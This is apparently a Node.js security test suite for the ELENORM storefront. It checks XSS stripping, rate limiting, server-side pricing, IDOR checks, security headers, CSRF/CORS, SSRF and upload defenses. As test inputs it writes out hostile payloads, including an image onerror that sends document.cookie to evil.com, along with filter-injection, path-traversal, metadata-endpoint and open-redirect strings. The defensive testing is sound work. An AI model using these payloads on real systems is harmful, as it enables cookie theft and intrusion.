/**
 * ELENORM AUTOMATED SECURITY & PENETRATION TEST SUITE
 *
 * Verifies platform hardening against vulnerabilities identified in
 * Ryan Naghibzadeh's "Vibe Code Safely" security breakdown:
 *
 * 1. Input Sanitization & Stored XSS Neutralization
 * 2. Multi-Tier Sliding-Window Rate Limiting (Anti-Abuse / 429)
 * 3. Canonical Server-Side Price & Financial Integrity (Anti-Tampering)
 * 4. IDOR Resistance & Multi-Factor Order Lookup Enforcement
 * 5. Secret Key & Environment Boundary Sanitization
 * 6. Production Security Headers & Framing Defenses
 */

import assert from "node:assert";
import fs from "node:fs";
import path from "node:path";
import { stripHtmlTags, sanitizePlainText } from "../src/lib/sanitize.ts";
import {
  assertCheckoutRateLimit,
  assertPromoRateLimit,
  assertTrackOrderRateLimit,
  assertAuthRateLimit,
  checkMemoryRateLimit,
} from "../src/lib/rate-limit.server.ts";
import { resolveProductPricing } from "../src/lib/pricing.ts";
import { safeOrTerm } from "../src/lib/postgrest.ts";
import {
  NON_RESTORABLE_TABLES,
  SENSITIVE_SITE_SETTING_KEYS,
  sanitizeSiteSettingsRowsForExport,
} from "../src/lib/backup-policy.ts";
import {
  buildStorefrontCsp,
  buildAdminCsp,
  applyUnifiedSecurityHeaders,
  validateMutatingOrigin,
  corsHeadersForRequest,
  safeRelativePath,
  sanitizeErrorMessage,
} from "../src/lib/http-security.ts";
import { extractTrustedClientIp, parseBoundedJson } from "../src/lib/request-guards.ts";
import {
  isBlockedIp,
  assertSafeExternalUrl,
  isAllowedWebPushEndpoint,
  isSafeAnalyticsId,
  ALLOWED_ADMIN_UPLOAD_MIMES,
  safeStorageKey,
} from "../src/lib/ssrf-rules.ts";
import { scanClientBundle } from "./verify-bundle-secrets.mjs";

let passedTests = 0;
let totalTests = 0;

function it(desc, fn) {
  totalTests++;
  try {
    fn();
    console.log(`  ✔ PASS ${desc}`);
    passedTests++;
  } catch (err) {
    console.error(`  ✖ FAIL ${desc}`);
    console.error(`    Error: ${err.message}`);
    process.exitCode = 1;
  }
}

async function itAsync(desc, fn) {
  totalTests++;
  try {
    await fn();
    console.log(`  ✔ PASS ${desc}`);
    passedTests++;
  } catch (err) {
    console.error(`  ✖ FAIL ${desc}`);
    console.error(`    Error: ${err.message}`);
    process.exitCode = 1;
  }
}

console.log("\n=======================================================");
console.log("  ELENORM PENETRATION & SECURITY AUDIT TEST SUITE      ");
console.log("=======================================================\n");

// ---------------------------------------------------------------------------
// 1. INPUT SANITIZATION & STORED XSS NEUTRALIZATION
// ---------------------------------------------------------------------------
console.log("1. Input Sanitization & Stored XSS Neutralization (Phase 6)");

it("strips active <script> tags and embedded code execution", () => {
  const payload = "<script>alert('xss')</script>John Doe";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, "John Doe");
});

it("strips event handlers and malicious inline images", () => {
  const payload =
    "<img src=x onerror=\"fetch('https://evil.com?c=' + document.cookie)\">Dhanmondi 32";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, "Dhanmondi 32");
});

it("strips dangerous SVG execution payloads", () => {
  const payload = "<svg/onload=alert(1)>Special Instructions";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, "Special Instructions");
});

it("strips javascript: pseudo-protocols from anchors", () => {
  const payload = "<a href=\"javascript:alert('pwned')\">Click here</a>Excellent Quality";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, "Click hereExcellent Quality");
});

it("preserves legitimate Bengali and Unicode characters", () => {
  const payload = "ধানমন্ডি, ঢাকা — বাড়ি #১২, রোড #৪";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, payload);
});

// ---------------------------------------------------------------------------
// 2. SLIDING-WINDOW RATE LIMITING & ANTI-ABUSE GATES
// ---------------------------------------------------------------------------
console.log("\n2. Sliding-Window Rate Limiting & Anti-Abuse (Phase 5)");

it("enforces sliding-window counting mechanics correctly", () => {
  const ip = "test-rate-limit-1-" + Date.now();
  // 3 requests allowed in 60s
  assert.strictEqual(checkMemoryRateLimit(`test:${ip}`, 3, 60), true);
  assert.strictEqual(checkMemoryRateLimit(`test:${ip}`, 3, 60), true);
  assert.strictEqual(checkMemoryRateLimit(`test:${ip}`, 3, 60), true);
  // 4th request must fail
  assert.strictEqual(checkMemoryRateLimit(`test:${ip}`, 3, 60), false);
});

await itAsync("assertCheckoutRateLimit throws HTTP 429 when threshold (5) exceeded", async () => {
  const ip = "192.168.10.1-" + Date.now();
  for (let i = 0; i < 5; i++) {
    await assertCheckoutRateLimit(ip);
  }
  let caught = null;
  try {
    await assertCheckoutRateLimit(ip);
  } catch (e) {
    caught = e;
  }
  assert.ok(caught instanceof Response, "Must throw Response instance");
  assert.strictEqual(caught.status, 429, "Status must be 429 Too Many Requests");
  const body = await caught.json();
  assert.strictEqual(body.code, "RATE_LIMIT_EXCEEDED");
});

await itAsync("assertPromoRateLimit throws HTTP 429 when threshold (10) exceeded", async () => {
  const ip = "192.168.10.2-" + Date.now();
  for (let i = 0; i < 10; i++) {
    await assertPromoRateLimit(ip);
  }
  let caught = null;
  try {
    await assertPromoRateLimit(ip);
  } catch (e) {
    caught = e;
  }
  assert.ok(caught instanceof Response, "Must throw Response instance");
  assert.strictEqual(caught.status, 429, "Status must be 429 Too Many Requests");
});

await itAsync(
  "assertTrackOrderRateLimit throws HTTP 429 when threshold (15) exceeded",
  async () => {
    const ip = "192.168.10.3-" + Date.now();
    for (let i = 0; i < 15; i++) {
      await assertTrackOrderRateLimit(ip);
    }
    let caught = null;
    try {
      await assertTrackOrderRateLimit(ip);
    } catch (e) {
      caught = e;
    }
    assert.ok(caught instanceof Response, "Must throw Response instance");
    assert.strictEqual(caught.status, 429, "Status must be 429 Too Many Requests");
  },
);

await itAsync("assertAuthRateLimit throws HTTP 429 when threshold (5) exceeded", async () => {
  const id = "attacker@evil.com-" + Date.now();
  for (let i = 0; i < 5; i++) {
    await assertAuthRateLimit(id);
  }
  let caught = null;
  try {
    await assertAuthRateLimit(id);
  } catch (e) {
    caught = e;
  }
  assert.ok(caught instanceof Response, "Must throw Response instance");
  assert.strictEqual(caught.status, 429, "Status must be 429 Too Many Requests");
});

// ---------------------------------------------------------------------------
// 3. CANONICAL SERVER-SIDE FINANCIAL INTEGRITY (ANTI-TAMPERING)
// ---------------------------------------------------------------------------
console.log("\n3. Canonical Server-Side Price & Financial Integrity (Phase 4)");

it("verifies resolveProductPricing strictly enforces sale window timestamps and bounds", () => {
  const now = new Date("2026-12-15T12:00:00Z");

  const expiredSale = resolveProductPricing(
    {
      price_bdt: 299,
      compare_at_price_bdt: 599,
      sale_starts_at: "2024-01-01T00:00:00Z",
      sale_ends_at: "2024-01-02T00:00:00Z",
    },
    now,
  );
  assert.strictEqual(expiredSale.isOnSale, false, "Expired sale must not be active");
  assert.strictEqual(expiredSale.compareAtPriceBdt, null, "Expired sale clears compareAt");

  const futureSale = resolveProductPricing(
    {
      price_bdt: 199,
      compare_at_price_bdt: 699,
      sale_starts_at: "2099-01-01T00:00:00Z",
      sale_ends_at: "2099-01-02T00:00:00Z",
    },
    now,
  );
  assert.strictEqual(futureSale.isOnSale, false, "Future sale must not be active");

  const invalidCompare = resolveProductPricing(
    {
      price_bdt: 599,
      compare_at_price_bdt: 499,
      sale_starts_at: "2020-01-01T00:00:00Z",
      sale_ends_at: "2099-01-01T00:00:00Z",
    },
    now,
  );
  assert.strictEqual(invalidCompare.isOnSale, false, "compare_at <= price must not render sale");

  const activeSale = resolveProductPricing(
    {
      price_bdt: 449,
      compare_at_price_bdt: 749,
      sale_starts_at: "2020-01-01T00:00:00Z",
      sale_ends_at: "2099-01-01T00:00:00Z",
    },
    now,
  );
  assert.strictEqual(activeSale.isOnSale, true, "Active sale must be active");
  assert.strictEqual(activeSale.savingsBdt, 300);
  assert.strictEqual(activeSale.discountPercent, 40);
});

it("verifies checkout schema does not accept client-submitted prices", () => {
  const ordersFile = fs.readFileSync(path.resolve("src/lib/orders.functions.ts"), "utf-8");
  // Check that itemSchema does NOT allow price_bdt from client
  assert.ok(
    !ordersFile.includes("price_bdt: z.number()") && !ordersFile.includes("price: z.number()"),
    "Client checkout schema must not allow client-supplied prices",
  );
  assert.ok(
    ordersFile.includes("effectivePrice("),
    "Authoritative effectivePrice must be computed from product row",
  );
});

// ---------------------------------------------------------------------------
// 4. IDOR RESISTANCE & MULTI-FACTOR ORDER ENFORCEMENT
// ---------------------------------------------------------------------------
console.log("\n4. IDOR Resistance & Multi-Factor Verification (Phase 3)");

it("verifies getOrder and getPublicOrderInvoice enforce ownership or staff roles", () => {
  const ordersFile = fs.readFileSync(path.resolve("src/lib/orders.functions.ts"), "utf-8");
  const invoiceFile = fs.readFileSync(path.resolve("src/lib/public-invoice.functions.ts"), "utf-8");

  assert.ok(
    ordersFile.includes("order.user_id && !isStaff && callerId !== order.user_id"),
    "getOrder must deny access to unauthorized users for registered orders",
  );
  assert.ok(
    invoiceFile.includes("order.user_id && !isStaff && callerId !== order.user_id"),
    "getPublicOrderInvoice must deny access to unauthorized users for registered orders",
  );
});

it("verifies lookupOrder requires multi-factor phone/email match and masks address", () => {
  const ordersFile = fs.readFileSync(path.resolve("src/lib/orders.functions.ts"), "utf-8");
  assert.ok(
    ordersFile.includes("assertTrackOrderRateLimit"),
    "lookupOrder must be rate limited against enumeration attacks",
  );
  assert.ok(
    ordersFile.includes("orderContactMatches"),
    "lookupOrder must strictly verify phone or email match",
  );
  assert.ok(
    ordersFile.includes('street.slice(0, 4) + "•••"'),
    "Unauthenticated order lookups must mask street address",
  );
});

// ---------------------------------------------------------------------------
// 5. SECRET KEY & ENVIRONMENT BOUNDARY SANITIZATION
// ---------------------------------------------------------------------------
console.log("\n5. Secret Key & Environment Boundary Sanitization (Phase 1)");

it("confirms service role key and courier secrets are never prefixed with VITE_", () => {
  const envContent = fs.existsSync(".env") ? fs.readFileSync(".env", "utf-8") : "";
  const lines = envContent.split("\n");
  for (const line of lines) {
    if (line.includes("SERVICE_ROLE") || line.includes("SECRET") || line.includes("API_KEY")) {
      if (!line.startsWith("#") && line.includes("=")) {
        assert.ok(
          !line.trim().startsWith("VITE_SUPABASE_SERVICE") &&
            !line.trim().startsWith("VITE_PATHAO_CLIENT_SECRET") &&
            !line.trim().startsWith("VITE_BREVO_API_KEY") &&
            !line.trim().startsWith("VITE_RESEND_API_KEY"),
          `Secret key must not be exposed with VITE_ prefix: ${line}`,
        );
      }
    }
  }
});

it("confirms client.server is never imported into client routes or components", () => {
  const srcDir = path.resolve("src");
  function scan(dir) {
    const entries = fs.readdirSync(dir, { withFileTypes: true });
    for (const entry of entries) {
      const fullPath = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        if (entry.name !== "node_modules" && entry.name !== ".git") {
          scan(fullPath);
        }
      } else if (entry.isFile() && (entry.name.endsWith(".tsx") || entry.name.endsWith(".ts"))) {
        // Exclude server-only files and API route handlers
        const relative = path.relative(srcDir, fullPath).replace(/\\/g, "/");
        if (
          !relative.includes(".server.") &&
          !relative.endsWith(".server.ts") &&
          !relative.includes(".functions.") &&
          !relative.startsWith("routes/api/")
        ) {
          const content = fs.readFileSync(fullPath, "utf-8");
          assert.ok(
            !content.includes("client.server"),
            `Client file must not import client.server: ${fullPath}`,
          );
        }
      }
    }
  }
  scan(srcDir);
});

// ---------------------------------------------------------------------------
// 6. PRODUCTION SECURITY HEADERS & FRAMING DEFENSES
// ---------------------------------------------------------------------------
console.log("\n6. Production Security Headers & Framing Defenses (Phase 7)");

it("verifies clickjacking, sniffing, split CSP, and referrer security headers in server.ts and http-security.ts", () => {
  const serverFile = fs.readFileSync(path.resolve("src/server.ts"), "utf-8");
  const httpSecFile = fs.readFileSync(path.resolve("src/lib/http-security.ts"), "utf-8");
  assert.ok(
    serverFile.includes("validateMutatingOrigin") && serverFile.includes("applyUnifiedSecurityHeaders"),
    "server.ts must wire validateMutatingOrigin and applyUnifiedSecurityHeaders",
  );
  assert.ok(
    httpSecFile.includes('"X-Frame-Options", "DENY"'),
    "X-Frame-Options: DENY must be enforced",
  );
  assert.ok(
    httpSecFile.includes('"X-Content-Type-Options", "nosniff"'),
    "X-Content-Type-Options: nosniff must be enforced",
  );
  assert.ok(
    httpSecFile.includes('"no-referrer"') &&
      httpSecFile.includes('"strict-origin-when-cross-origin"'),
    "Split Referrer-Policy (no-referrer admin, strict-origin storefront) must be enforced",
  );
  assert.ok(httpSecFile.includes("Strict-Transport-Security"), "HSTS header must be configured");
  assert.ok(httpSecFile.includes("frame-ancestors 'none'"), "frame-ancestors 'none' must be set");
  assert.ok(!httpSecFile.includes("'unsafe-eval'"), "CSP must not contain 'unsafe-eval'");
});

// ---------------------------------------------------------------------------
// 7. PHASE 1 — AUTH, RBAC, SEALED KEYS, BACKUPS & POSTGREST FILTER SAFETY
// ---------------------------------------------------------------------------
console.log("\n7. Phase 1 — Auth, RBAC, Sealed Keys & Backup Hardening");

it("verifies infrastructure secrets are write-only sealed in api-keys.server.ts", () => {
  const apiKeysFile = fs.readFileSync(path.resolve("src/lib/api-keys.server.ts"), "utf-8");
  for (const key of [
    "SUPABASE_SERVICE_ROLE_KEY",
    "META_CAPI_ACCESS_TOKEN",
    "CLARITY_API_TOKEN",
    "DEPLOY_WEBHOOK_SECRET",
    "STEADFAST_WEBHOOK_SECRET",
    "PATHAO_CLIENT_SECRET",
  ]) {
    assert.ok(apiKeysFile.includes(`"${key}"`), `${key} must be listed in SEALED_API_KEYS`);
  }
});

it("verifies backup restore allowlists exclude privilege/payment tables and sanitize exports", () => {
  assert.ok(NON_RESTORABLE_TABLES.has("user_roles"));
  assert.ok(NON_RESTORABLE_TABLES.has("admin_activity_log"));
  assert.ok(NON_RESTORABLE_TABLES.has("payment_methods"));
  assert.ok(SENSITIVE_SITE_SETTING_KEYS.has("pathao"));
  assert.ok(SENSITIVE_SITE_SETTING_KEYS.has("alerting"));

  const rows = [
    { key: "pathao", value: { client_secret: "secret123" } },
    { key: "analytics", value: { ga4_measurement_id: "G-123456", meta_capi_token: "raw-token" } },
    { key: "brand", value: { store_name: "ELENORM" } },
  ];
  const nonOwnerExport = sanitizeSiteSettingsRowsForExport(rows, false);
  assert.strictEqual(nonOwnerExport.some((r) => r.key === "pathao"), false);
  const analyticsRow = nonOwnerExport.find((r) => r.key === "analytics");
  assert.strictEqual(
    analyticsRow?.value && "meta_capi_token" in analyticsRow.value,
    false,
    "meta_capi_token must always be stripped from exports",
  );
});

it("verifies safeOrTerm neutralizes PostgREST .or() filter injection operators", () => {
  const cleaned = safeOrTerm("shirt,id.eq.1,name.ilike.*admin*(drop)");
  assert.ok(!cleaned.includes(","));
  assert.ok(!cleaned.includes("*"));
  assert.ok(!cleaned.includes("("));
  assert.ok(!cleaned.includes(")"));
});

// ---------------------------------------------------------------------------
// 8. PHASE 2 — DATABASE RLS, VIEWS & SECURITY DEFINER HARDENING
// ---------------------------------------------------------------------------
console.log("\n8. Phase 2 — Database RLS & SECURITY DEFINER Hardening");

it("verifies security migration enforces security_invoker views, forced webhook RLS, and RPC revocations", () => {
  const mig = fs.readFileSync(
    path.resolve("supabase/migrations/20261215000000_security_rls_rpc_fortress.sql"),
    "utf-8",
  );
  assert.ok(mig.includes("ALTER VIEW public.reviews_public SET (security_invoker = on)"));
  assert.ok(mig.includes("ALTER VIEW public.feature_flags_public SET (security_invoker = on)"));
  assert.ok(mig.includes("ALTER TABLE public.webhook_events FORCE ROW LEVEL SECURITY"));
  assert.ok(mig.includes("REVOKE ALL ON FUNCTION"));
  assert.ok(mig.includes("public.get_bestselling_product_ids(integer, integer, integer)"));
  assert.ok(mig.includes("pg_advisory_xact_lock"));
});

// ---------------------------------------------------------------------------
// 9. PHASE 3 — SPLIT CSP, CSRF ORIGIN, CORS, OPEN REDIRECTS & ERROR REDACTION
// ---------------------------------------------------------------------------
console.log("\n9. Phase 3 — Split CSP, CSRF Origin, CORS & Open Redirect Defenses");

it("verifies Admin CSP strips third-party tracking hosts and Storefront pins Supabase host", () => {
  const adminCsp = buildAdminCsp("https://exqlfjhfziivfdsurapc.supabase.co");
  assert.ok(!adminCsp.includes("facebook.net"), "Admin CSP must not allow Meta scripts");
  assert.ok(!adminCsp.includes("clarity.ms"), "Admin CSP must not allow Clarity");
  assert.ok(!adminCsp.includes("'unsafe-eval'"), "Admin CSP must forbid unsafe-eval");
  assert.ok(adminCsp.includes("frame-ancestors 'none'"));

  const sfCsp = buildStorefrontCsp("https://exqlfjhfziivfdsurapc.supabase.co");
  assert.ok(!sfCsp.includes("'unsafe-eval'"), "Storefront CSP must forbid unsafe-eval");
  assert.ok(sfCsp.includes("https://exqlfjhfziivfdsurapc.supabase.co"));

  const adminReq = new Request("https://admin.elenormbd.shop/admin/orders");
  const secured = applyUnifiedSecurityHeaders(adminReq, new Response("ok"));
  assert.strictEqual(secured.headers.get("Referrer-Policy"), "no-referrer");
  assert.strictEqual(secured.headers.get("X-Robots-Tag"), "noindex, nofollow");
});

it("verifies validateMutatingOrigin blocks cross-site POST and corsHeadersForRequest avoids wildcard", () => {
  const evilPost = new Request("https://www.elenormbd.shop/_server", {
    method: "POST",
    headers: { origin: "https://evil.example" },
  });
  const evilRes = validateMutatingOrigin(evilPost);
  assert.strictEqual(evilRes.ok, false);

  const crossSitePost = new Request("https://www.elenormbd.shop/_server", {
    method: "POST",
    headers: { "sec-fetch-site": "cross-site" },
  });
  assert.strictEqual(validateMutatingOrigin(crossSitePost).ok, false);

  const validPost = new Request("https://www.elenormbd.shop/_server", {
    method: "POST",
    headers: { origin: "https://www.elenormbd.shop" },
  });
  assert.strictEqual(validateMutatingOrigin(validPost).ok, true);

  const webhookPost = new Request("https://www.elenormbd.shop/api/public/webhooks/steadfast", {
    method: "POST",
    headers: { origin: "https://portal.steadfast.com.bd" },
  });
  assert.strictEqual(validateMutatingOrigin(webhookPost).ok, true);

  const untrustedCors = corsHeadersForRequest(
    new Request("https://www.elenormbd.shop/api/public/errors", {
      headers: { origin: "https://evil.example" },
    }),
    "POST, OPTIONS",
  );
  assert.strictEqual(untrustedCors["Access-Control-Allow-Origin"], undefined);
});

it("verifies safeRelativePath stops open redirects and sanitizeErrorMessage redacts DB internals", () => {
  assert.strictEqual(safeRelativePath("//evil.com"), "/");
  assert.strictEqual(safeRelativePath("https://evil.com/phish"), "/");
  assert.strictEqual(safeRelativePath("/\\evil.com"), "/");
  assert.strictEqual(safeRelativePath("javascript:alert(1)"), "/");
  assert.strictEqual(safeRelativePath("/admin/orders?page=2"), "/admin/orders?page=2");

  const redacted = sanitizeErrorMessage('ERROR: relation "public.api_keys" violates PGRST301');
  assert.ok(!redacted.includes("api_keys") && !redacted.includes("PGRST"));
});

// ---------------------------------------------------------------------------
// 10. PHASE 4 — TRUSTED PROXY IP & BOUNDED JSON ANTI-DOS GUARDS
// ---------------------------------------------------------------------------
console.log("\n10. Phase 4 — Trusted Proxy IP & Bounded JSON Anti-DoS Guards");

it("verifies extractTrustedClientIp ignores spoofed cf-connecting-ip and prefers Vercel headers", () => {
  const ip = extractTrustedClientIp(
    new Headers({
      "cf-connecting-ip": "1.2.3.4",
      "x-forwarded-for": "5.6.7.8, 9.10.11.12",
      "x-vercel-forwarded-for": "203.0.113.42, 10.0.0.1",
    }),
  );
  assert.strictEqual(ip, "203.0.113.42");
});

it("verifies parseBoundedJson rejects oversized (413) and deeply nested (400) payloads", () => {
  const big = JSON.stringify({ pad: "x".repeat(2048) });
  const r413 = parseBoundedJson(big, { maxBytes: 512, maxDepth: 6 });
  assert.strictEqual(r413.ok, false);
  assert.strictEqual(r413.status, 413);

  let nested = { a: 1 };
  for (let i = 0; i < 12; i++) nested = { n: nested };
  const r400 = parseBoundedJson(JSON.stringify(nested), { maxBytes: 10000, maxDepth: 6 });
  assert.strictEqual(r400.ok, false);
  assert.strictEqual(r400.status, 400);
});

// ---------------------------------------------------------------------------
// 11. PHASE 5 — SSRF, UPLOAD MIME/KEY, ANALYTICS ID, CRON & IFRAME SANDBOX
// ---------------------------------------------------------------------------
console.log("\n11. Phase 5 — SSRF, Upload MIME, Analytics ID, Cron & Sandbox Defenses");

it("verifies SSRF rules block loopback, RFC1918, cloud metadata, and IPv6 mapped internal targets", () => {
  for (const ip of ["127.0.0.1", "10.0.0.5", "172.16.5.4", "192.168.1.10", "169.254.169.254", "::1", "::ffff:127.0.0.1"]) {
    assert.strictEqual(isBlockedIp(ip), true, `Must block internal IP ${ip}`);
  }
  for (const badUrl of [
    "http://www.elenormbd.shop",
    "https://169.254.169.254/latest/meta-data/",
    "https://localhost/admin",
    "https://user:pass@www.elenormbd.shop/",
    "https://2130706433/",
  ]) {
    assert.throws(() => assertSafeExternalUrl(badUrl), `Must reject ${badUrl}`);
  }
  assert.strictEqual(
    assertSafeExternalUrl("https://www.elenormbd.shop/shop").hostname,
    "www.elenormbd.shop",
  );
  assert.strictEqual(isAllowedWebPushEndpoint("https://evil.example/push"), false);
  assert.strictEqual(isAllowedWebPushEndpoint("https://fcm.googleapis.com/fcm/send/token"), true);
});

it("verifies upload MIME allowlist, safeStorageKey, analytics IDs, cron timingSafeEqual, and sandboxed iframes", () => {
  assert.strictEqual(ALLOWED_ADMIN_UPLOAD_MIMES.has("image/svg+xml"), false);
  assert.strictEqual(ALLOWED_ADMIN_UPLOAD_MIMES.has("text/html"), false);
  assert.strictEqual(ALLOWED_ADMIN_UPLOAD_MIMES.has("image/png"), true);
  assert.throws(() => safeStorageKey("../evil.png"));
  assert.throws(() => safeStorageKey("custom-designs/../../secret", "custom-designs/"));
  assert.strictEqual(safeStorageKey("logo.webp", "brand/"), "brand/logo.webp");

  assert.strictEqual(isSafeAnalyticsId("ga4_measurement_id", "G-ABC123';alert(1)//"), false);
  assert.strictEqual(isSafeAnalyticsId("ga4_measurement_id", "G-ABCD1234"), true);

  const cronFile = fs.readFileSync(path.resolve("src/lib/cron-auth.server.ts"), "utf-8");
  assert.ok(cronFile.includes("timingSafeEqual"));

  const emailsRoute = fs.readFileSync(
    path.resolve("src/routes/_authenticated/admin/emails.tsx"),
    "utf-8",
  );
  const campaignsPanel = fs.readFileSync(
    path.resolve("src/components/admin/broadcasts/campaigns-panel.tsx"),
    "utf-8",
  );
  assert.ok(emailsRoute.includes('sandbox=""'));
  assert.ok(campaignsPanel.includes('sandbox=""'));
});

// ---------------------------------------------------------------------------
// 12. PHASE 6 — RUST ZIP-SLIP DEFENSE & CLIENT BUNDLE SECRET SCAN
// ---------------------------------------------------------------------------
console.log("\n12. Phase 6 — Rust Zip-Slip Guard & Client Bundle Secret Scan");

it("verifies Rust backup archive sanitizer enforces Zip-Slip path validation", () => {
  const backupRs = fs.readFileSync(path.resolve("crates/elenorm-core/src/backup.rs"), "utf-8");
  assert.ok(backupRs.includes("sanitize_zip_entry_name"));
  assert.ok(backupRs.includes("seen_names.insert"));
});

it("verifies compiled client JS bundle has 0 leaked secrets, process.env refs, or server modules", () => {
  const res = scanClientBundle({ strictMissing: false });
  if (!res.skipped) {
    assert.strictEqual(
      res.ok,
      true,
      `Bundle secret scan failed:\n${res.findings.join("\n")}`,
    );
  }
});

const pct = totalTests > 0 ? Math.round((passedTests / totalTests) * 100) : 0;
console.log("\n=======================================================");
console.log(`  AUDIT SUMMARY: ${passedTests} / ${totalTests} TESTS PASSED (${pct}%)`);
console.log("=======================================================\n");

if (passedTests === totalTests) {
  console.log("✔ ALL SECURITY GATES VERIFIED RESILIENT AND OPERATIONAL\n");
  process.exit(0);
} else {
  console.error("✖ SOME SECURITY VERIFICATIONS FAILED\n");
  process.exit(1);
}
